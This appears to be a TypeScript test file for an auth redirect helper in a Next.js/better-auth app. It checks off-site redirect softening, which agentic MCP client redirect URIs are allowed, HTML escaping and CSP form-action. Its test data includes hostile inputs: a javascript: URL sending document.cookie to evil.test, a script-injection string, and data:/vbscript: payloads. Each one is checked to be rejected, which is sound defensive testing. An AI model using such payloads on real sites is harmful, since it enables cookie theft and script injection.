import { describe, expect, test } from "bun:test";
import { isSafeUrlScheme } from "@better-auth/core/utils/url";
import nextConfig from "../../next.config";
import { isNavigation, leavesSite, metaRefreshHtml, softenOffSiteRedirect } from "./auth-redirect";

const ORIGIN = "https://internal.example.com";
const OWN = new Set([ORIGIN]);

/** MCP client 的 redirect_uri：使用者要求必須能連的 agentic 服務。 */
const AGENTIC_REDIRECT_URIS = [
  // loopback http，任何 port（Claude Code、Codex CLI、Gemini CLI、Grok Bot）
  "http://127.0.0.1:33418/callback",
  "http://localhost:18787/callback",
  "http://[::1]:5555/oauth/callback",
  // https web clients
  "https://claude.ai/api/mcp/auth_callback",
  "https://claude.com/api/mcp/auth_callback",
  "https://chatgpt.com/connector_platform_oauth_redirect",
  "https://chat.openai.com/aip/callback",
  "https://cursor.com/agents/mcp/oauth/callback",
  "https://www.cursor.com/agents/mcp/oauth/callback",
  "https://vscode.dev/redirect",
  "https://insiders.vscode.dev/redirect",
  "https://perplexity.ai/rest/connections/oauth_callback",
  "https://www.perplexity.ai/rest/connections/oauth_callback",
  "https://grok.com/oauth/callback",
  // native-app custom schemes
  "cursor://anysphere.cursor-retrieval/oauth/callback",
  "vscode://vscode.github-authentication/did-authenticate",
  "vscode-insiders://vscode.github-authentication/did-authenticate",
  "windsurf://codeium.windsurf/oauth/callback",
];

function post(headers: Record<string, string>): Request {
  return new Request(`${ORIGIN}/api/auth/sign-in/email`, { method: "POST", headers });
}

function redirectTo(location: string, status = 302): Response {
  const headers = new Headers({ location });
  headers.append("set-cookie", "session_token=abc; Path=/; HttpOnly");
  headers.append("set-cookie", "oidc_login_prompt=; Max-Age=0; Path=/");
  return new Response(null, { status, headers });
}

const NAVIGATE = { "sec-fetch-mode": "navigate", accept: "text/html" };
const FETCH = { "sec-fetch-mode": "cors", accept: "application/json" };

describe("softenOffSiteRedirect: no cross-site 3xx answers a POST", () => {
  test("form POST (navigate) → 200 meta refresh, cookies kept", async () => {
    const res = softenOffSiteRedirect(
      post(NAVIGATE),
      redirectTo("https://claude.ai/api/mcp/auth_callback?code=c1&state=s1"),
      OWN,
    );
    expect(res.status).toBe(200);
    expect(res.headers.get("location")).toBeNull();
    expect(res.headers.get("content-type")).toContain("text/html");
    expect(res.headers.getSetCookie()).toHaveLength(2);
    const html = await res.text();
    expect(html).toContain(
      '<meta http-equiv="refresh" content="0;url=https://claude.ai/api/mcp/auth_callback?code=c1&amp;state=s1">',
    );
    expect(html).toContain('<a href="https://claude.ai/api/mcp/auth_callback?code=c1&amp;state=s1">');
  });

  test("fetch POST (signIn.email) → 200 { redirect, url } for better-auth's redirectPlugin", async () => {
    const res = softenOffSiteRedirect(
      post(FETCH),
      redirectTo("http://localhost:18787/callback?code=c1"),
      OWN,
    );
    expect(res.status).toBe(200);
    expect(res.headers.get("location")).toBeNull();
    expect((await res.json()) as unknown).toEqual({ redirect: true, url: "http://localhost:18787/callback?code=c1" });
    expect(res.headers.getSetCookie()).toHaveLength(2);
  });

  test("every agentic redirect_uri is treated as leaving the site and softened", () => {
    for (const uri of AGENTIC_REDIRECT_URIS) {
      for (const status of [301, 302, 303, 307, 308]) {
        const res = softenOffSiteRedirect(post(NAVIGATE), redirectTo(uri, status), OWN);
        expect(res.status).toBe(200);
        expect(res.headers.get("location")).toBeNull();
      }
    }
  });

  test("same-site hop to our MCP authorize counts as leaving (its next hop is the client)", () => {
    const res = softenOffSiteRedirect(
      post(NAVIGATE),
      redirectTo("/api/auth/mcp/authorize?client_id=x&response_type=code"),
      OWN,
    );
    expect(res.status).toBe(200);
  });

  test("same-site redirects and GETs are untouched", () => {
    const dashboard = redirectTo("/dashboard");
    expect(softenOffSiteRedirect(post(NAVIGATE), dashboard, OWN)).toBe(dashboard);

    const get = new Request(`${ORIGIN}/api/auth/callback/google`, { headers: NAVIGATE });
    const offsite = redirectTo("https://claude.ai/api/mcp/auth_callback?code=c1");
    expect(softenOffSiteRedirect(get, offsite, OWN)).toBe(offsite);

    const ok = new Response("{}", { status: 200 });
    expect(softenOffSiteRedirect(post(FETCH), ok, OWN)).toBe(ok);
  });

  test("the meta refresh URL is HTML-escaped", () => {
    const html = metaRefreshHtml('https://evil.example/"><script>alert(1)</script>');
    expect(html).not.toContain("<script>");
    expect(html).toContain("&quot;&gt;&lt;script&gt;");
  });
});

describe("softenOffSiteRedirect: never turns a script-capable redirect into a navigation", () => {
  for (const [label, headers] of [["navigate", NAVIGATE], ["fetch", FETCH]] as const) {
    for (const location of [
      "javascript:fetch('https://evil.test/?'+document.cookie)",
      "data:text/html,<script>alert(1)</script>",
      "vbscript:msgbox(1)",
      "ftp://example.test/cb",
    ]) {
      test(`${label}: ${location.slice(0, 12)}… → 400, no Location, URL not echoed`, async () => {
        const res = softenOffSiteRedirect(post(headers), redirectTo(location), OWN);
        expect(res.status).toBe(400);
        expect(res.headers.get("location")).toBeNull();
        expect(await res.text()).not.toContain(location.split(":")[0] + ":");
      });
    }
  }

  test("every agentic client redirect_uri is still navigated to", async () => {
    for (const uri of AGENTIC_REDIRECT_URIS) {
      const res = softenOffSiteRedirect(post(FETCH), redirectTo(`${uri}?code=c`), OWN);
      expect(res.status).toBe(200);
    }
  });
});

describe("isNavigation / leavesSite", () => {
  test("Sec-Fetch-Mode decides; Accept is the fallback", () => {
    expect(isNavigation(post({ "sec-fetch-mode": "navigate" }))).toBe(true);
    expect(isNavigation(post({ "sec-fetch-mode": "cors", accept: "text/html" }))).toBe(false);
    expect(isNavigation(post({ accept: "text/html,application/xhtml+xml" }))).toBe(true);
    expect(isNavigation(post({ accept: "application/json" }))).toBe(false);
  });

  test("custom schemes have an opaque origin and always leave", () => {
    expect(leavesSite(new URL("cursor://anysphere.cursor-retrieval/oauth/callback"), OWN)).toBe(true);
    expect(leavesSite(new URL(`${ORIGIN}/dashboard`), OWN)).toBe(false);
  });
});

describe("agentic clients can register their redirect_uri", () => {
  // better-auth 的 /mcp/register 對 redirect_uris 只做 isSafeUrlScheme（擋 javascript:/data:/vbscript:），
  // /mcp/authorize 再逐字比對註冊過的值。我們沒有額外的 redirect_uri 白名單；這裡鎖住
  // 「上游的這道檢查不會擋掉常見的 agentic client」。
  test.each(AGENTIC_REDIRECT_URIS)("%s", (uri) => {
    expect(isSafeUrlScheme(uri)).toBe(true);
  });

  test("dangerous schemes are still rejected", () => {
    expect(isSafeUrlScheme("javascript:alert(1)")).toBe(false);
    expect(isSafeUrlScheme("data:text/html,hi")).toBe(false);
  });
});

describe("CSP form-action stays 'self'", () => {
  test("enforced and report-only CSP both keep form-action 'self' with no extra origins", async () => {
    const rules = await nextConfig.headers!();
    const csp = rules
      .flatMap((r) => r.headers)
      .filter((h) => h.key.startsWith("Content-Security-Policy"));
    expect(csp.length).toBeGreaterThanOrEqual(2);
    for (const { value } of csp) {
      const formAction = value
        .split(";")
        .map((d) => d.trim())
        .find((d) => d.startsWith("form-action"));
      expect(formAction).toBe("form-action 'self'");
    }
  });
});
